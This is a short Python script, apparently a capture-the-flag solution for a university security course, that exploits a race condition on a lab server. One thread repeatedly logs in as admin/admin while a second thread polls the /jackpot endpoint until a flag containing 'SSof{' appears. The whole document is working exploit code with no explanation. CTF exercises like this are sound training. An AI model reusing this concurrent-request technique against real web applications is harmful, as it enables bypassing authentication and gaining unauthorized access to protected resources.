import requests
import threading

SERVER = "http://mustard.stt.rnl.tecnico.ulisboa.pt:23652"

s = requests.Session()
s.get(SERVER)

login_credentials = {"username": "admin", "password": "admin"}

got_flag = threading.Event()

def login():
    while not got_flag.is_set():
        s.post(SERVER + "/login", data=login_credentials)

def jackpot(): 
    while not got_flag.is_set():
        res = s.get(SERVER + "/jackpot")
        if "SSof{" in res.text:
            print(res.text)
            got_flag.set()

threading.Thread(target=login).start()
threading.Thread(target=jackpot).start()